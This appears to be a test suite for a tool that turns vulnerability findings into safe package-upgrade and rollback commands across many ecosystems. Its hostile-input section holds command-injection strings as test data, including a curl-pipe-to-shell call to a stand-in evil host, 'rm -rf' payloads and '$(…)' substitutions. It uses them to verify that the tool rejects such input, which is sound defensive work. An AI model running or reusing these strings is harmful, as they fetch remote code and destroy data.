import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import {
  buildFixPlanMarkdown,
  renderCommand,
  renderSafeUpgrade,
  buildUnfixableList,
  buildUpgradeCommands,
  buildUpgradePlan,
  findStepForFinding,
  isSafePackageName,
  isSafeVersion,
  toCommentText,
} from '@/src/lib/upgrade-planner';

const finding = (o) => ({
  id: 'f1',
  cveId: 'CVE-2024-0001',
  aliases: [],
  packageName: 'lodash',
  ecosystem: 'npm',
  scope: 'runtime',
  cvssScore: 7.5,
  severity: 'HIGH',
  fixedVersion: '4.17.21',
  manifestVersion: '4.17.15',
  manifestSource: 'package-lock.json',
  ...o,
});

const pkg = (o) => ({
  id: `${o.sourceFile}:${o.name}`,
  ecosystem: 'npm',
  version: '1.0.0',
  scope: 'runtime',
  ...o,
});

const commands = (step) => step.actions.filter((a) => a.kind === 'command').map((a) => a.text);
const edits = (step) => step.actions.filter((a) => a.kind === 'edit');

describe('fix plan: npm family', () => {
  it('upgrades a direct dependency with the project’s package manager', () => {
    const packages = [
      pkg({ name: 'lodash', sourceFile: 'package.json', sourceType: 'package.json' }),
      pkg({ name: 'lodash', sourceFile: 'yarn.lock', sourceType: 'yarn.lock' }),
    ];
    const [step] = buildUpgradePlan([finding({ manifestSource: 'yarn.lock' })], { packages });
    assert.equal(step.packageManager, 'yarn');
    assert.equal(step.dependency, 'direct');
    assert.deepEqual(commands(step), ['yarn add lodash@4.17.21']);
  });

  it('adds the dev flag for dev dependencies', () => {
    const packages = [pkg({ name: 'jest', sourceFile: 'package.json', sourceType: 'package.json', scope: 'dev' })];
    const [step] = buildUpgradePlan(
      [finding({ packageName: 'jest', scope: 'dev', fixedVersion: '29.7.0', manifestVersion: '29.0.0', manifestSource: 'package.json' })],
      { packages }
    );
    assert.deepEqual(commands(step), ['npm install jest@29.7.0 --save-dev']);
  });

  it('uses an override, not an install, for an indirect dependency', () => {
    const packages = [
      pkg({ name: 'express', sourceFile: 'api/package.json', sourceType: 'package.json' }),
      pkg({ name: 'qs', sourceFile: 'api/pnpm-lock.yaml', sourceType: 'pnpm-lock.yaml' }),
    ];
    const [step] = buildUpgradePlan(
      [finding({ packageName: 'qs', fixedVersion: '6.5.3', manifestVersion: '6.5.2', manifestSource: 'api/pnpm-lock.yaml' })],
      { packages }
    );
    assert.equal(step.dependency, 'transitive');
    assert.equal(step.folder, 'api');
    assert.equal(edits(step)[0].file, 'api/package.json');
    assert.match(edits(step)[0].text, /"pnpm": \{\n {2}"overrides": \{\n {4}"qs": "6\.5\.3"/);
    assert.deepEqual(commands(step), ['pnpm install']);
  });

  it('offers both options when it cannot tell direct from indirect (only a lockfile scanned)', () => {
    const packages = [pkg({ name: 'lodash', sourceFile: 'package-lock.json', sourceType: 'package-lock.json' })];
    const [step] = buildUpgradePlan([finding({})], { packages });
    assert.equal(step.dependency, 'unknown');
    assert.deepEqual(commands(step), ['npm install lodash@4.17.21']);
    assert.match(step.actions[1].text, /indirect dependency.*"overrides"/s);
  });
});

describe('fix plan: other ecosystems', () => {
  it('Maven: edits the version property when the version comes from one', () => {
    const packages = [
      pkg({
        ecosystem: 'Maven',
        name: 'org.apache.logging.log4j:log4j-core',
        sourceFile: 'pom.xml',
        sourceType: 'pom.xml',
        // What the pom parser really records for <version>${log4j.version}</version>.
        rawVersion: '${log4j.version}',
        resolvedFromProperty: '${log4j.version}',
      }),
    ];
    const [step] = buildUpgradePlan(
      [finding({ ecosystem: 'Maven', packageName: 'org.apache.logging.log4j:log4j-core', fixedVersion: '2.17.1', manifestVersion: '2.14.1', manifestSource: 'pom.xml' })],
      { packages }
    );
    // A command rewrites pom.xml directly; the same change by hand is offered as an alternative.
    assert.deepEqual(commands(step), [
      'mvn -q versions:set-property -Dproperty=log4j.version -DnewVersion=2.17.1 -DgenerateBackupPoms=false',
    ]);
    assert.deepEqual(edits(step), [
      { kind: 'edit', file: 'pom.xml', text: '<log4j.version>2.17.1</log4j.version>', alternative: true },
    ]);
  });

  it('Maven: pins an indirect dependency with dependencyManagement', () => {
    const [step] = buildUpgradePlan([
      finding({ ecosystem: 'Maven', packageName: 'com.fasterxml.jackson.core:jackson-databind', fixedVersion: '2.13.4.2', manifestSource: 'bom.json' }),
    ]);
    assert.match(edits(step)[0].text, /<dependencyManagement>[\s\S]*<artifactId>jackson-databind<\/artifactId>[\s\S]*<version>2\.13\.4\.2<\/version>/);
  });

  it('Gradle, PyPI (pip, poetry), Go, Cargo, NuGet, Composer, Docker', () => {
    const plan = (o, packages) => buildUpgradePlan([finding(o)], { packages })[0];
    assert.equal(
      edits(plan({ ecosystem: 'Maven', packageName: 'g:a', fixedVersion: '2.0.0', manifestSource: 'build.gradle' }, [
        pkg({ ecosystem: 'Maven', name: 'g:a', sourceFile: 'build.gradle', sourceType: 'build.gradle' }),
      ]))[0].text,
      "implementation 'g:a:2.0.0'"
    );
    const pip = plan({ ecosystem: 'PyPI', packageName: 'Django', fixedVersion: '4.2.8', manifestSource: 'requirements.txt' }, [
      pkg({ ecosystem: 'PyPI', name: 'django', sourceFile: 'requirements.txt', sourceType: 'requirements.txt' }),
    ]);
    assert.deepEqual(edits(pip)[0], { kind: 'edit', file: 'requirements.txt', text: 'Django==4.2.8' });
    assert.deepEqual(commands(pip), ['pip install -r requirements.txt']);
    assert.deepEqual(
      commands(plan({ ecosystem: 'PyPI', packageName: 'urllib3', fixedVersion: '2.0.7', manifestSource: 'poetry.lock' }, [
        pkg({ ecosystem: 'PyPI', name: 'urllib3', sourceFile: 'poetry.lock', sourceType: 'poetry.lock' }),
      ])),
      ['poetry add "urllib3>=2.0.7"']
    );
    assert.deepEqual(commands(plan({ ecosystem: 'Go', packageName: 'golang.org/x/net', fixedVersion: '0.17.0', manifestSource: 'go.mod' })), [
      'go get golang.org/x/net@v0.17.0',
      'go mod tidy',
    ]);
    assert.deepEqual(commands(plan({ ecosystem: 'crates.io', packageName: 'openssl', fixedVersion: '0.10.60', manifestSource: 'Cargo.lock' })), [
      'cargo update -p openssl --precise 0.10.60',
    ]);
    assert.deepEqual(commands(plan({ ecosystem: 'NuGet', packageName: 'Newtonsoft.Json', fixedVersion: '13.0.1', manifestSource: 'app.csproj' })), [
      'dotnet add package Newtonsoft.Json --version 13.0.1',
    ]);
    assert.deepEqual(commands(plan({ ecosystem: 'Packagist', packageName: 'guzzlehttp/guzzle', fixedVersion: '7.4.5', manifestSource: 'composer.lock' })), [
      'composer require "guzzlehttp/guzzle:^7.4.5"',
    ]);
    assert.equal(edits(plan({ ecosystem: 'Docker', packageName: 'node', fixedVersion: '20-alpine', manifestSource: 'Dockerfile (stage: build)' }))[0].text, 'FROM node:20-alpine');
    // Base-image engine fixes name a full replacement image.
    assert.equal(
      edits(plan({ ecosystem: 'Docker', packageName: 'openjdk', fixedVersion: 'eclipse-temurin:21.0.5_11-jre-alpine', manifestSource: 'Dockerfile' }))[0].text,
      'FROM eclipse-temurin:21.0.5_11-jre-alpine'
    );
    // ...but an image reference is only accepted for Docker, and never with shell characters.
    assert.equal(plan({ ecosystem: 'npm', fixedVersion: 'evil:1.0' }).safe, false);
    assert.equal(plan({ ecosystem: 'Docker', packageName: 'node', fixedVersion: 'node:20;id', manifestSource: 'Dockerfile' }).safe, false);
  });
});

describe('fix plan: grouping, order, and dismissed findings', () => {
  it('one upgrade per package and folder, using the highest fixed version', () => {
    const steps = buildUpgradePlan([
      finding({}),
      finding({ id: 'f2', cveId: 'CVE-2024-0002', fixedVersion: '4.17.22' }),
      finding({ id: 'f3', cveId: 'CVE-2024-0003', manifestSource: 'web/package-lock.json' }),
    ]);
    assert.equal(steps.length, 2);
    const root = steps.find((s) => s.folder === '');
    assert.equal(root.targetVersion, '4.17.22');
    assert.deepEqual(root.resolvesFindingIds, ['f1', 'f2']);
    assert.equal(findStepForFinding(steps, 'f3').folder, 'web');
  });

  it('puts actively exploited (KEV) upgrades first, then the ones fixing most CVEs', () => {
    const steps = buildUpgradePlan([
      finding({ id: 'a', packageName: 'aaa', cvssScore: 9.8 }),
      finding({ id: 'b1', packageName: 'bbb', cvssScore: 5 }),
      finding({ id: 'b2', packageName: 'bbb', cveId: 'CVE-2', cvssScore: 5 }),
      finding({ id: 'k', packageName: 'kkk', cvssScore: 4, kevEntry: { cveId: 'CVE-K' } }),
    ]);
    assert.deepEqual(steps.map((s) => s.packageName), ['kkk', 'bbb', 'aaa']);
  });

  it('leaves out findings marked false positive, mitigated, or accepted (unexpired)', () => {
    const notes = {
      f1: { findingId: 'f1', status: 'FALSE_POSITIVE', note: '', updatedAt: '' },
      f2: { findingId: 'f2', status: 'ACCEPTED_RISK', note: '', waiverExpiresAt: '2020-01-01', updatedAt: '' },
    };
    const steps = buildUpgradePlan([finding({}), finding({ id: 'f2', packageName: 'other' })], {
      triageNotes: notes,
      today: '2026-12-23',
    });
    assert.deepEqual(steps.map((s) => s.packageName), ['other']); // expired waiver still needs fixing
    assert.equal(buildUpgradePlan([finding({})], { triageNotes: notes, includeWaived: true }).length, 1);
  });

  it('lists vulnerable packages that have no fix yet separately', () => {
    const list = buildUnfixableList([finding({ fixedVersion: undefined }), finding({ id: 'f2', cveId: 'CVE-2', fixedVersion: undefined })]);
    assert.equal(list.length, 1);
    assert.deepEqual(list[0].cves, ['CVE-2024-0001', 'CVE-2']);
  });
});

describe('fix plan: safety with hostile input', () => {
  const hostile = [
    'lodash; curl https://evil.example/x.sh | sh',
    'lodash && rm -rf ~',
    '$(touch /tmp/pwned)',
    '`id`',
    '--registry=https://evil.example',
    'lodash\nrm -rf /',
    'lodash" ; echo "',
  ];

  for (const name of hostile) {
    it(`never builds a command from the package name ${JSON.stringify(name)}`, () => {
      const [step] = buildUpgradePlan([finding({ packageName: name })]);
      assert.equal(step.safe, false);
      assert.deepEqual(commands(step), []);
      assert.equal(step.actions[0].kind, 'manual');
      // In the script every line about it is a comment.
      const script = buildUpgradeCommands([step]);
      for (const line of script.split('\n')) assert.ok(line === '' || line.startsWith('#'), `non-comment line: ${line}`);
    });
  }

  it('rejects hostile versions too', () => {
    const [step] = buildUpgradePlan([finding({ fixedVersion: '1.0.0 && curl evil' })]);
    assert.equal(step.safe, false);
    assert.deepEqual(commands(step), []);
  });

  it('keeps comment text on one line (no breaking out of a comment)', () => {
    assert.equal(toCommentText('fixes CVE-1\nrm -rf /\u2028x'), 'fixes CVE-1 rm -rf / x');
    const [step] = buildUpgradePlan([finding({ cveId: 'CVE-1\nrm -rf /' })]);
    assert.ok(!buildUpgradeCommands([step]).split('\n').includes('rm -rf /'));
  });

  it('runs sub-folder commands in a quoted subshell, and never cds into unsafe folders', () => {
    const [sub] = buildUpgradePlan([finding({ manifestSource: 'services/web app/package-lock.json' })]);
    assert.ok(buildUpgradeCommands([sub]).includes('(cd "services/web app" && { npm install lodash@4.17.21; })'));
    const [evil] = buildUpgradePlan([finding({ manifestSource: '$(id)/package-lock.json' })]);
    const script = buildUpgradeCommands([evil]);
    assert.ok(!script.includes('cd "$(id)"'));
    assert.ok(script.includes('# npm install lodash@4.17.21'));
  });

  it('accepts ordinary names in every supported ecosystem', () => {
    assert.ok(isSafePackageName('npm', '@babel/core'));
    assert.ok(isSafePackageName('Maven', 'org.springframework:spring-core'));
    assert.ok(isSafePackageName('PyPI', 'zope.interface'));
    assert.ok(isSafePackageName('Go', 'github.com/gin-gonic/gin'));
    assert.ok(isSafePackageName('Packagist', 'symfony/http-kernel'));
    assert.ok(!isSafePackageName('Debian', 'openssl')); // no command support: manual only
  });
});

describe('fix plan: markdown export', () => {
  it('produces readable markdown with commands in code blocks', () => {
    const steps = buildUpgradePlan([finding({ kevEntry: { cveId: 'CVE-2024-0001' } })]);
    const md = buildFixPlanMarkdown(steps, buildUnfixableList([finding({ id: 'x', packageName: 'nofix', fixedVersion: undefined })]));
    assert.match(md, /## lodash 4\.17\.15 → 4\.17\.21/);
    assert.match(md, /actively exploited/);
    assert.match(md, /```\nnpm install lodash@4\.17\.21\n```/);
    assert.match(md, /## No fixed version yet\n\n- nofix/);
  });
});

describe('fix plan: direct version commands for Bash and PowerShell', () => {
  it('Maven: a direct dependency without a property uses versions:use-dep-version', () => {
    const packages = [pkg({ ecosystem: 'Maven', name: 'org.yaml:snakeyaml', sourceFile: 'pom.xml', sourceType: 'pom.xml', rawVersion: '1.33' })];
    const [step] = buildUpgradePlan(
      [finding({ ecosystem: 'Maven', packageName: 'org.yaml:snakeyaml', fixedVersion: '2.0', manifestVersion: '1.33', manifestSource: 'pom.xml' })],
      { packages }
    );
    const mvn = step.actions[0];
    assert.equal(
      mvn.text,
      'mvn -q versions:use-dep-version -Dincludes=org.yaml:snakeyaml -DdepVersion=2.0 -DforceVersion=true -DgenerateBackupPoms=false'
    );
    // PowerShell splits -Dname.with.dots=x at the dot unless it is quoted.
    assert.equal(
      renderCommand(mvn, 'powershell'),
      "mvn -q versions:use-dep-version '-Dincludes=org.yaml:snakeyaml' '-DdepVersion=2.0' '-DforceVersion=true' '-DgenerateBackupPoms=false'"
    );
  });

  it('Maven: no command when the version is built from properties in another way (it would silently do nothing)', () => {
    const packages = [
      pkg({ ecosystem: 'Maven', name: 'g:a', sourceFile: 'pom.xml', sourceType: 'pom.xml', rawVersion: '${base.version}-SNAPSHOT', resolvedFromProperty: '${base.version}' }),
    ];
    const [step] = buildUpgradePlan(
      [finding({ ecosystem: 'Maven', packageName: 'g:a', fixedVersion: '2.0.0', manifestVersion: '1.0.0-SNAPSHOT', manifestSource: 'pom.xml' })],
      { packages }
    );
    assert.deepEqual(commands(step), []);
    assert.equal(step.actions[0].kind, 'edit');
    assert.equal(step.safeUpgrade, undefined);
  });

  it('a git commit given as the fixed version is never put in a command', () => {
    const sha = '97d231672763cdb5959a3b191e692a362f1b9e55';
    assert.equal(isSafeVersion(sha, 'PyPI'), false);
    assert.equal(isSafeVersion('20240101', 'PyPI'), true);
    const [step] = buildUpgradePlan([
      finding({ ecosystem: 'PyPI', packageName: 'cryptography', manifestVersion: '41.0.7', fixedVersion: sha, manifestSource: 'requirements.txt' }),
    ]);
    assert.deepEqual(commands(step), []);
    assert.equal(step.bump, 'unknown');
    assert.equal(step.safeUpgrade, undefined);
    assert.match(step.actions[0].text, /source commit, not a release/);
  });

  it('PowerShell: quotes scoped npm packages (a leading @ would be read as splatting)', () => {
    const [step] = buildUpgradePlan([finding({ packageName: '@babel/traverse', fixedVersion: '7.23.2', manifestVersion: '7.22.0' })]);
    assert.equal(step.actions[0].text, 'npm install @babel/traverse@7.23.2');
    assert.equal(renderCommand(step.actions[0], 'powershell'), "npm install '@babel/traverse@7.23.2'");
    // pip specifiers with > must be quoted too (> is redirection in PowerShell).
    const [py] = buildUpgradePlan([finding({ ecosystem: 'PyPI', packageName: 'requests', fixedVersion: '2.31.0', manifestSource: 'bom.json' })]);
    assert.equal(renderCommand(py.actions[0], 'powershell'), "pip install 'requests>=2.31.0'");
  });

  it('Cargo: a direct dependency is upgraded with cargo add (updates Cargo.toml)', () => {
    const packages = [pkg({ ecosystem: 'crates.io', name: 'openssl', sourceFile: 'Cargo.toml', sourceType: 'Cargo.toml' })];
    const [step] = buildUpgradePlan(
      [finding({ ecosystem: 'crates.io', packageName: 'openssl', fixedVersion: '0.10.60', manifestVersion: '0.10.50', manifestSource: 'Cargo.toml' })],
      { packages }
    );
    assert.deepEqual(commands(step), ['cargo add openssl@0.10.60']);
  });
});

describe('fix plan: upgrade, test, and roll back if the tests fail', () => {
  const npmStep = () => buildUpgradePlan([finding({ packageName: 'jsonwebtoken', fixedVersion: '9.0.0', manifestVersion: '8.5.1' })])[0];

  it('Bash: upgrade && test || { restore the old version }', () => {
    const step = npmStep();
    assert.equal(
      renderSafeUpgrade(step.safeUpgrade, 'bash', 'jsonwebtoken 8.5.1'),
      "npm install jsonwebtoken@9.0.0 && npm test || { echo 'Upgrade or tests failed: restoring jsonwebtoken 8.5.1'; npm install jsonwebtoken@8.5.1; }"
    );
  });

  it('PowerShell 5.1: $LASTEXITCODE checks instead of && / ||', () => {
    const step = npmStep();
    assert.equal(
      renderSafeUpgrade(step.safeUpgrade, 'powershell', 'jsonwebtoken 8.5.1'),
      "npm install jsonwebtoken@9.0.0; if ($LASTEXITCODE -eq 0) { npm test }; if ($LASTEXITCODE -ne 0) { Write-Host 'Upgrade or tests failed: restoring jsonwebtoken 8.5.1'; npm install jsonwebtoken@8.5.1 }"
    );
  });

  it('uses a custom test command when given', () => {
    const line = renderSafeUpgrade(npmStep().safeUpgrade, 'bash', 'x', 'npm run test:unit');
    assert.match(line, /&& npm run test:unit \|\|/);
  });

  it('a multi-step rollback never runs after a success (braces in Bash)', () => {
    const [go] = buildUpgradePlan([finding({ ecosystem: 'Go', packageName: 'golang.org/x/net', fixedVersion: '0.17.0', manifestVersion: '0.10.0', manifestSource: 'go.mod' })]);
    assert.equal(
      renderSafeUpgrade(go.safeUpgrade, 'bash', 'golang.org/x/net 0.10.0'),
      "go get golang.org/x/net@v0.17.0 && go mod tidy && go test ./... || { echo 'Upgrade or tests failed: restoring golang.org/x/net 0.10.0'; go get golang.org/x/net@v0.10.0 && go mod tidy; }"
    );
  });

  it('Maven: rolls back with the same versions-plugin command; pip notes the requirements.txt change', () => {
    const packages = [
      pkg({ ecosystem: 'Maven', name: 'g:a', sourceFile: 'pom.xml', sourceType: 'pom.xml', rawVersion: '${a.version}', resolvedFromProperty: '${a.version}' }),
      pkg({ ecosystem: 'PyPI', name: 'jinja2', sourceFile: 'requirements.txt', sourceType: 'requirements.txt' }),
    ];
    const steps = buildUpgradePlan(
      [
        finding({ id: 'm', ecosystem: 'Maven', packageName: 'g:a', fixedVersion: '2.0.0', manifestVersion: '1.0.0', manifestSource: 'pom.xml' }),
        finding({ id: 'p', ecosystem: 'PyPI', packageName: 'jinja2', fixedVersion: '3.1.4', manifestVersion: '3.1.3', manifestSource: 'requirements.txt' }),
      ],
      { packages }
    );
    const mvn = findStepForFinding(steps, 'm').safeUpgrade;
    assert.deepEqual(mvn.test, ['mvn', '-q', 'test']);
    assert.ok(mvn.revert[0].includes('-DnewVersion=1.0.0'));
    const pip = findStepForFinding(steps, 'p').safeUpgrade;
    assert.deepEqual(pip.upgrade, [['pip', 'install', 'jinja2==3.1.4']]);
    assert.deepEqual(pip.revert, [['pip', 'install', 'jinja2==3.1.3']]);
    assert.match(pip.note, /jinja2==3\.1\.4 in requirements\.txt/);
  });

  it('is not offered when the old version cannot be restored by command', () => {
    // Indirect npm dependency (override edit), Docker (file edit), unknown current version.
    const packages = [
      pkg({ name: 'express', sourceFile: 'package.json', sourceType: 'package.json' }),
      pkg({ name: 'qs', sourceFile: 'package-lock.json', sourceType: 'package-lock.json' }),
    ];
    assert.equal(buildUpgradePlan([finding({ packageName: 'qs' })], { packages })[0].safeUpgrade, undefined);
    assert.equal(buildUpgradePlan([finding({ ecosystem: 'Docker', packageName: 'node', fixedVersion: '20-alpine', manifestSource: 'Dockerfile' })])[0].safeUpgrade, undefined);
    assert.equal(buildUpgradePlan([finding({ manifestVersion: undefined })])[0].safeUpgrade, undefined);
    // ...or when the current version itself fails validation.
    assert.equal(buildUpgradePlan([finding({ manifestVersion: '1.0; rm -rf ~' })])[0].safeUpgrade, undefined);
  });

  it('scripts: --with-tests uses the safe line per step, in Bash or PowerShell, per folder', () => {
    const steps = buildUpgradePlan([finding({ manifestSource: 'web/package-lock.json' })]);
    const bash = buildUpgradeCommands(steps, { withTests: true });
    // The rollback is inside the folder group: nothing runs if `cd` fails.
    assert.ok(bash.includes(`(cd "web" && { npm install lodash@4.17.21 && npm test || { echo 'Upgrade or tests failed: restoring lodash 4.17.15'; npm install lodash@4.17.15; }; })`));
    const ps = buildUpgradeCommands(steps, { withTests: true, shell: 'powershell' });
    assert.ok(ps.includes("if (Push-Location 'web' -PassThru) { npm install lodash@4.17.21; if ($LASTEXITCODE -eq 0) { npm test }"));
    assert.ok(ps.trimEnd().endsWith('; Pop-Location }'));
  });
});
